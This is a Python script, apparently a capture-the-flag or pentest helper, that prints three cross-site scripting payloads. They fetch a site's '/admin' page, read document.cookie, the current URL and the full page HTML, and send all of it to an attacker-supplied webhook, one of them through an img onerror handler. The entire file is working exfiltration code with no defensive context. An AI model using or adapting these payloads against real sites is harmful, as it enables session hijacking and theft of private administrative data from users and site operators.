import argparse
import html


def payload_admin_html(webhook: str) -> str:
    return f"""<script>
fetch('/admin')
  .then(r => r.text())
  .then(htmlData => {{
    fetch('{webhook}', {{
      method: 'POST',
      mode: 'no-cors',
      body: JSON.stringify({{
        path: '/admin',
        data: btoa(unescape(encodeURIComponent(htmlData)))
      }})
    }});
  }})
  .catch(e => {{
    fetch('{webhook}?err=' + btoa(String(e)), {{ mode: 'no-cors' }});
  }});
</script>"""


def payload_recon(webhook: str) -> str:
    return f"""<script>
(function() {{
  var data = {{
    cookie: btoa(document.cookie || 'no_cookie'),
    url: btoa(location.href),
    html: btoa(unescape(encodeURIComponent(document.documentElement.outerHTML)))
  }};
  fetch('{webhook}', {{
    method: 'POST',
    mode: 'no-cors',
    body: JSON.stringify(data)
  }});
}})();
</script>"""


def payload_img(webhook: str) -> str:
    safe = html.escape(webhook, quote=True)
    return (
        f'<img src=x onerror="fetch(\'{safe}?c=\'+btoa(document.cookie),'
        " {mode:'no-cors'})\">"
    )


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate XSS LEAK payloads")
    parser.add_argument("webhook", help="Webhook URL used to exfiltrate data")
    args = parser.parse_args()

    print("=== Payload 1: Fetch /admin HTML ===")
    print(payload_admin_html(args.webhook))
    print()
    print("=== Payload 2: Recon Bundle ===")
    print(payload_recon(args.webhook))
    print()
    print("=== Payload 3: img onerror Fallback ===")
    print(payload_img(args.webhook))


if __name__ == "__main__":
    main()
